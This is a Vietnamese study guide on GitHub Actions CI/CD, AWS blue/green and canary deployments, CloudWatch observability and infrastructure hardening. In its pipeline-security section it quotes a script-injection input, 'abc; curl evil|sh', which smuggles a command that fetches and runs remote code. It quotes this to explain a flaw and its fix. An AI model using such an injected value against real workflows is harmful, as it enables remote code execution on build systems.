# Chi tiết 3/3 — CI/CD, chiến lược deploy, observability & hardening (A4, A5, A6)

> Bản chi tiết cho mục A6–A8 của [phase0-tong-hop.md](phase0-tong-hop.md).
> Trước: [2/3 mạng + compute](phase0-chi-tiet-2-mang-compute.md) · IAM: [phase0-iam-chi-tiet.md](phase0-iam-chi-tiet.md)

---

## 1. CI/CD (A4)

### 1.1 CI vs CD
| | CI — Continuous Integration | CD — Continuous Delivery / Deployment |
|---|---|---|
| Mục tiêu | Mỗi thay đổi được **kiểm tra tự động** và tạo **artifact** | Đưa artifact lên môi trường |
| ShipFast | `ci.yml`: lint → test → build image arm64 → Trivy → push ECR `:<sha7>` | `terraform.yml` (hạ tầng), `deploy-bluegreen.yml` (app) |
| Delivery vs Deployment | — | **Delivery**: sẵn sàng deploy, có **bước duyệt tay** (ShipFast dùng environment reviewer). **Deployment**: tự động hoàn toàn đến production |

### 1.2 Artifact bất biến — "build một lần, chạy mọi nơi"
```
commit a1b2c3d ─► build 1 lần ─► scan ĐÚNG image đó ─► push shipfast:a1b2c3d (immutable)
                                                        ├─► dev
                                                        └─► prod   (cùng image, khác config)
```
- **Không build lại** cho từng môi trường: build lại có thể ra image khác (base image vừa cập nhật, thư viện mới) → thứ đã test ở dev ≠ thứ chạy ở prod.
- Tag = git SHA → từ image truy ngược đúng commit; rollback = chạy lại tag cũ.
- Re-run job → tag đã tồn tại → kiểm tra trước khi push (**idempotent**).

### 1.3 Giải phẫu GitHub Actions ↔ AWS
| GitHub Actions | Ý nghĩa | Tương đương AWS (Phase 2) |
|---|---|---|
| Workflow (`on:` trigger) | Pipeline | **CodePipeline** (source trigger, filter theo branch/path ở pipeline V2) |
| Job (`runs-on`) | Máy ảo mới tinh chạy các bước | Action **CodeBuild** |
| Step (`run` / `uses`) | Lệnh / action có sẵn | Lệnh trong `buildspec.yml` (phase install / pre_build / build / post_build) |
| `needs:` | Thứ tự, job sau chờ job trước xanh | Thứ tự stage / `runOrder` |
| `environment:` + required reviewer | Dừng chờ duyệt | **Manual approval** action (+ SNS) |
| `concurrency` | Không chạy chồng | Execution mode **QUEUED / SUPERSEDED / PARALLEL** |
| Cache (`type=gha`, pip cache) | Tăng tốc build | CodeBuild **local cache / S3 cache** |
| `runs-on: ubuntu-24.04-arm` | Build arm native | CodeBuild **ARM_CONTAINER** |
| Secrets / variables | Cấu hình pipeline | Parameter Store / Secrets Manager trong buildspec |

### 1.4 Pipeline Terraform: plan ở PR, apply sau duyệt
```
PR ──► static (fmt, validate, tflint, checkov) ──► plan (role read-only) ──► comment vào PR
merge ──► static ──► apply ⏸ duyệt ──► plan lại + apply ĐÚNG file plan (role apply)
```
- **Plan read-only** vì PR là code **chưa được review** (có thể sửa workflow để làm việc xấu).
- **Plan lại trước khi apply**: `main` có thể đã khác lúc PR, hạ tầng có thể bị sửa tay (drift).
- **Apply bằng file plan** (`terraform apply tfplan`): áp đúng thứ vừa in, không hỏi lại.
- **Concurrency `cancel-in-progress: false`**: huỷ apply giữa chừng → hạ tầng dở dang + kẹt lock.
- Tương đương CFN (Phase 1): **change set** (xem trước) → execute.

### 1.5 Shift-left security — chặn lỗi càng sớm càng rẻ
| Công cụ | Bắt | Tương đương AWS trong đề |
|---|---|---|
| ruff, pytest | Lỗi code, logic | CodeBuild test reports |
| **Trivy** (image) | CVE trong gói OS / thư viện | **Inspector** / ECR enhanced scanning |
| tflint | Lỗi Terraform mà validate bỏ qua | cfn-lint |
| **checkov** | Cấu hình kém an toàn (SG mở, bucket không log...) | **CloudFormation Guard**, Config rules (proactive), **CFN Hooks** |
| Review code | Lỗi bảo mật/hiệu năng | **CodeGuru Reviewer** |

### 1.6 Bảo mật chính pipeline
- **OIDC** thay access key (IAM chi tiết mục 5).
- `permissions:` tối thiểu ở đầu workflow, mở thêm theo từng job (`id-token: write`, `pull-requests: write`).
- **Script injection**: `${{ inputs.x }}` được thay vào script **trước khi** bash chạy → input `abc; curl evil|sh` thành lệnh thật. Cách đúng: đưa qua `env:` rồi dùng `"$X"`.
- Không dùng `pull_request_target` (chạy với quyền của repo gốc cho code từ fork).
- Pin action theo **commit SHA** (production) — tag có thể bị chiếm và đổi.
- Repo public: log Actions và comment plan ai cũng đọc được → không `echo` secret; biến `sensitive`.

### 1.7 Bảo vệ nhánh
- **Ruleset** `main`: cấm push thẳng, cấm force push, bắt buộc PR.
- **Bẫy path filter**: workflow chỉ chạy khi sửa `app/**` → nếu bắt buộc check đó, PR chỉ sửa docs **kẹt mãi** "Waiting for status". Cách production: workflow "gate" luôn chạy + `paths-filter`.

---

## 2. Chiến lược deploy (A5)

### 2.1 Bảng so sánh
| Chiến lược | Cách làm | Downtime | Capacity lúc deploy | Rollback | Chi phí thêm |
|---|---|---|---|---|---|
| **All at once / in-place** | Thay bản mới trên mọi máy cùng lúc | **Có** | Giảm về 0 trong chốc lát | Chậm (deploy lại) | Không |
| **Rolling** | Thay từng batch | Không | **Giảm** 1 batch | Chậm | Không |
| **Rolling with additional batch** | Thêm 1 batch mới trước rồi rolling | Không | Giữ nguyên | Chậm | 1 batch |
| **Immutable** | Dựng nhóm máy mới hoàn toàn, xong mới bỏ cũ | Không | Giữ nguyên | Nhanh (bỏ nhóm mới) | Gấp đôi tạm thời |
| **Blue/green** | 2 môi trường song song, **chuyển traffic** | Không | Giữ nguyên | **Tức thì** (chuyển traffic về) | Gấp đôi tạm thời |
| **Canary** | Chuyển % nhỏ trước, chờ, rồi phần còn lại | Không | Giữ nguyên | Tức thì, **ít người bị ảnh hưởng** | Gấp đôi tạm thời |
| **Linear** | Chuyển đều N% mỗi M phút | Không | Giữ nguyên | Tức thì | Gấp đôi tạm thời |

Tên trong dịch vụ AWS:
- **CodeDeploy EC2/on-prem**: in-place (`AllAtOnce`, `HalfAtATime`, `OneAtATime`) hoặc blue/green (chuyển ALB **all at once**).
- **CodeDeploy ECS / Lambda**: `Canary10Percent5Minutes`, `Linear10PercentEvery1Minute`, `AllAtOnce`.
- **Elastic Beanstalk**: all at once, rolling, rolling with additional batch, immutable, traffic splitting (canary), blue/green bằng **swap environment URL**.

### 2.2 Blue/green tự làm của ShipFast
```
active = blue → idle = green
1. Ghi /shipfast/dev/green/image_tag = <tag mới>
2. Scale ASG green 0 → 2 (user data đọc tag ở bước 1)
3. Chờ TG green 2/2 healthy                    ── timeout → ROLLBACK
4. Smoke test qua header X-Target-Color: green  ── sai     → ROLLBACK
5. Trọng số 90/10 → ủ 3' → 50/50 → ủ 3' → 0/100 → ủ 3'
   (traffic giả + kiểm tra alarm mỗi 15s)       ── ALARM   → ROLLBACK
6. active_color = green
7. Giữ blue 15' (rollback tức thì) → scale blue về 0
ROLLBACK = trọng số về blue 100 (vài giây) + scale green về 0
```

### 2.3 Các ý thiết kế quan trọng
| Ý | Giải thích |
|---|---|
| **2 target group** | Alarm tách theo màu → biết lỗi từ **bản mới** hay bản cũ |
| **Header rule để smoke test** | Gọi thẳng màu idle khi nó còn 0% traffic thật (CodeDeploy ECS dùng **test listener** port riêng) |
| **Bake time ≥ 3 phút** | Metric ALB phân giải 1 phút + alarm đánh giá ~1 phút → ủ ngắn hơn thì alarm chưa kịp kêu |
| **Traffic giả** | Dev không có người dùng → không có 5xx → alarm không bao giờ kêu. Production: traffic thật / **Synthetics canary** |
| **Giữ màu cũ 15'** | Lỗi xuất hiện muộn (rò bộ nhớ, job định kỳ) → rollback = đổi trọng số thay vì deploy lại 10 phút |
| **Nguồn sự thật = SSM** | Script deploy, script rollback, user data cùng đọc `active_color` / `image_tag` → phối hợp được (cleanup không tắt màu đã được rollback về) |
| **Ranh giới Terraform ↔ pipeline** | `ignore_changes` cho trọng số listener, `desired_capacity`, `image_tag` → `terraform apply` không "giật" traffic về cấu hình ban đầu |
| **Script tách khỏi workflow** | Chạy được từ laptop, debug nhanh; đổi CI không phải viết lại |
| **Concurrency group riêng cho rollback** | Job deploy còn giữ group trong 15' chờ tắt màu cũ; rollback dùng chung group thì phải xếp hàng đúng lúc cần nhất |

### 2.4 Giới hạn của blue/green
- **Database dùng chung 2 màu** → migration phải **tương thích ngược**: *expand* (thêm cột, bản cũ vẫn chạy) → deploy → *contract* (xoá cột cũ ở lần deploy sau). Xoá/đổi tên cột ngay → rollback về bản cũ là lỗi.
- **Session/state trong máy** → người dùng bị đăng xuất khi chuyển màu (vì vậy C1 đưa session vào Redis).
- **Gấp đôi tài nguyên** trong lúc deploy.
- **Connection draining**: chuyển trọng số chỉ ảnh hưởng request **mới**; scale màu cũ về 0 thì ALB chờ request dở (deregistration delay) rồi mới terminate.

### 2.5 Các cách chuyển traffic khác (đề hay so sánh)
| Cách | Ưu | Nhược |
|---|---|---|
| **ALB weighted target groups** (ShipFast) | Tức thì, chính xác | Trong phạm vi 1 ALB |
| **Route 53 weighted** | Giữa region/ALB khác nhau | **TTL + cache DNS** của client → chậm, không dứt khoát |
| **CodeDeploy** | Có sẵn hook, auto rollback theo alarm | EC2 blue/green chỉ all-at-once |
| **ASG instance refresh** | Rolling có checkpoint, MinHealthyPercentage, auto rollback | Không có 2 môi trường song song |
| **Lambda alias** | Trọng số giữa 2 version | Chỉ Lambda |
| **API Gateway canary** | % traffic sang stage canary | Chỉ API Gateway |
| **CloudFront continuous deployment** | Staging distribution theo % / header | Chỉ CloudFront |

### 2.6 Bài học bash từ script deploy
- `set -euo pipefail`: dừng khi lỗi, biến chưa khai báo, lỗi giữa pipe.
- **`set -e` không có tác dụng** trong hàm được gọi ở vế trái của `||` / trong `if` → lệnh quan trọng (`modify-listener`, `update-auto-scaling-group`) phải tự `|| die`. Không thì rollback hỏng mà không báo lỗi.
- Kiểm tra lần cuối khi hết giờ ủ: vòng lặp kiểm tra 15s/lần có thể bỏ lỡ alarm kêu ở 15s cuối.

---

## 3. Observability (A6)

### 3.1 Ba câu hỏi
| Câu hỏi | Công cụ |
|---|---|
| Có chuyện gì không? (phát hiện) | **Alarm**, EventBridge → SNS → email |
| Ở đâu? (khoanh vùng) | **Dashboard**, metric theo màu / ASG / RDS |
| Vì sao? (điều tra) | **Logs Insights**, access log ALB, WAF log, (C5: **X-Ray trace**) |

Ba "trụ cột": **metrics** (con số theo thời gian), **logs** (sự kiện chi tiết), **traces** (đường đi của 1 request qua nhiều dịch vụ).

### 3.2 Metric
- **Namespace** (`AWS/ApplicationELB`, `AWS/RDS`, `CWAgent`, `ShipFast`) + **metric name** + **dimensions** (`LoadBalancer`, `TargetGroup`, `AutoScalingGroupName`...). Mỗi tổ hợp dimension là **1 metric riêng** (tính tiền riêng với custom metric).
- EC2 mặc định: CPU, network, disk I/O, status check (5 phút; detailed monitoring 1 phút). **Không có RAM, % đĩa** → cần **CloudWatch Agent**.
- Metric ALB quan trọng: `RequestCount`, `TargetResponseTime`, `HTTPCode_Target_5XX_Count` (app trả) vs `HTTPCode_ELB_5XX_Count` (ALB tự sinh: 502/503/504), `HealthyHostCount`, `UnHealthyHostCount`.

### 3.3 CloudWatch Agent
- Cài trên máy, config JSON lưu ở **SSM Parameter Store** (tên `AmazonCloudWatch-*` để `CloudWatchAgentServerPolicy` đọc được).
- `append_dimensions` (thêm `InstanceId`, `AutoScalingGroupName`) + **`aggregation_dimensions`** (gửi thêm bản gộp theo ASG → alarm không phụ thuộc instance ID).
- Thu được: memory, disk, swap, process (**procstat**), **log file** trên máy, StatsD/collectd, **OTLP traces** (dùng ở C5).
- Phân phối hàng loạt: **SSM Run Command** document `AmazonCloudWatch-ManageAgent` / State Manager.

### 3.4 Alarm
| Tham số | Ý nghĩa | Ví dụ ShipFast |
|---|---|---|
| `period` | Độ dài 1 datapoint | 60s (latency), 300s (RDS) |
| `statistic` / `extended_statistic` | Sum, Average, Min, Max / **p90, p99** | Latency dùng **p90** (average che "đuôi chậm") |
| `evaluation_periods` (N) + `datapoints_to_alarm` (M) | Cần **M trong N** datapoint vượt ngưỡng | 3/5 → bỏ qua đỉnh nhọn |
| `treat_missing_data` | `missing` / `notBreaching` / `breaching` / `ignore` | `notBreaching` cho metric chỉ có khi có lỗi/traffic |
| Trạng thái | `OK`, `ALARM`, `INSUFFICIENT_DATA` | |
| Actions | SNS, Auto Scaling, **EC2 action** (stop/terminate/reboot/**recover**), SSM OpsItem/Incident, Lambda | SNS |

- **Composite alarm**: biểu thức `ALARM("a") OR ALARM("b")` → 1 sự cố = 1 email (chống **alarm fatigue**). Có thể **suppress** trong lúc bảo trì.
- **Anomaly detection**: dải kỳ vọng học từ lịch sử (hợp metric có chu kỳ ngày/tuần) — B20.
- **Metric math**: tỉ lệ lỗi = `5xx / RequestCount * 100` — B20.
- Test thông báo: `aws cloudwatch set-alarm-state`.

### 3.5 Logs
| Tính năng | Làm gì | Ghi nhớ |
|---|---|---|
| **Retention** | Tự xoá log cũ | Mặc định **vĩnh viễn** → luôn đặt |
| **Metric filter** | Đếm dòng log khớp mẫu → metric | Chỉ áp cho log **mới**; JSON pattern `{ ($.status >= 500) }`; thử bằng `test-metric-filter` |
| **Logs Insights** | Query tương tác | Tính tiền theo GB quét |
| **Subscription filter** | Đẩy log **real-time** → Kinesis / Firehose / Lambda / OpenSearch | Gom log nhiều account (B21) |
| **Export to S3** | Xuất hàng loạt | **Không** real-time |
| Contributor Insights | Top-N (IP gọi nhiều nhất...) | |
| Data protection policy | Che PII trong log | |

### 3.6 EventBridge
- Phản ứng **sự kiện** ("chuyện gì vừa xảy ra"), không phải con số. Nguồn: dịch vụ AWS (ASG, EC2 state change, CodePipeline, GuardDuty, Health, Config...), CloudTrail API call, app tự gửi.
- **Event pattern** với **content filtering**: `prefix`, `anything-but`, `numeric`, `exists`...
- **Input transformer**: rút event JSON dài thành tin nhắn dễ đọc.
- Target: SNS, Lambda, **SSM Automation**, Step Functions, SQS... → nền của **auto-remediation** (Domain 5).
- Project: ASG `EC2 Instance Launch Unsuccessful` → SNS.

### 3.7 SNS
- Topic → subscription (email cần **xác nhận**, SQS, Lambda, HTTP, SMS...).
- **Topic policy** cho service principal (`cloudwatch`, `events`, `budgets`) + `aws:SourceAccount`.
- Mã hoá bằng key **AWS-managed `aws/sns`** → CloudWatch/EventBridge **không publish được** (key policy không cho service). Dùng CMK có key policy phù hợp.
- Vì sao topic ở `bootstrap`: subscription email phải xác nhận lại mỗi lần topic bị tạo lại.

### 3.8 Dashboard
- JSON gồm widget (metric, text, log query, alarm status), lưới 24 cột. 3 dashboard đầu miễn phí.
- Widget "Request theo màu" dạng **stacked** → nhìn thấy traffic chuyển blue → green lúc deploy.
- Cross-account dashboard / **CloudWatch cross-account observability** (B20).

---

## 4. Hardening & chi phí (A6)

### 4.1 Tagging
- `default_tags`: Project, Env, ManagedBy, Repo, **Owner, CostCenter**.
- **Không lan xuống EC2/EBS do ASG tạo** → đọc `data "aws_default_tags"` rồi đưa vào `tag_specifications` của launch template.
- Lọc chi phí theo tag: **activate cost allocation tags** ở management account (hiệu lực ~24h, chỉ từ lúc activate).
- Quản tag toàn Org: **tag policy** (B28); phân quyền theo tag: **ABAC** (B27).

### 4.2 WAF
| Khái niệm | Ý nghĩa |
|---|---|
| Web ACL | Tập rule, `default_action` allow/block; scope `REGIONAL` (ALB, API GW, AppSync, Cognito...) hoặc `CLOUDFRONT` (tạo ở us-east-1) |
| Managed rule group | Bộ rule của AWS/Marketplace (`CommonRuleSet` ~ OWASP, `SQLiRuleSet`, `KnownBadInputs`, Bot Control...); dùng `override_action` (`none` = giữ hành động, `count` = chỉ đếm để thử) |
| Rate-based rule | Chặn IP vượt N request / 5 phút |
| Khác | IP set, geo match, regex, label |
| Log | CloudWatch Logs (`aws-waf-logs-*`), S3, Firehose |
| Không gắn được | **NLB** |
| Cả Org | **Firewall Manager** (B28). DDoS: Shield Standard (miễn phí, L3/L4), **Shield Advanced** (trả phí, DRT, bảo vệ chi phí khi bị DDoS) |

### 4.3 TLS (khi có domain)
- **ACM**: chứng chỉ public miễn phí, tự gia hạn, xác thực bằng DNS (Route 53). Không export được private key. Chứng chỉ cho **CloudFront phải ở us-east-1**.
- Listener HTTPS + `ssl_policy = ELBSecurityPolicy-TLS13-1-2-2021-06` (TLS 1.2+); listener 80 chỉ **redirect 301** sang 443.
- C5: CloudFront cho HTTPS miễn phí qua `*.cloudfront.net` khi chưa có domain.

### 4.4 Teardown an toàn
- `deletion_protection` chặn cả `terraform destroy` → `teardown.sh` apply `-target` tắt cờ trước rồi mới destroy.
- **Kiểm tra sót** những thứ tính tiền theo giờ: ALB, NAT, RDS, EC2, Elastic IP, WAF.
- Giữ `bootstrap` (state, OIDC, ECR, SNS, budget) — sống lâu, gần như miễn phí.

### 4.5 Budgets
- Theo dõi **actual** (đã tiêu) và **forecasted** (dự báo cuối kỳ) → cảnh báo sớm.
- **Budget actions**: tự gắn SCP/IAM policy chặn tạo tài nguyên hoặc stop EC2/RDS khi vượt.
- Liên quan: **Cost Explorer**, **Cost Anomaly Detection**, Compute Optimizer, Trusted Advisor.
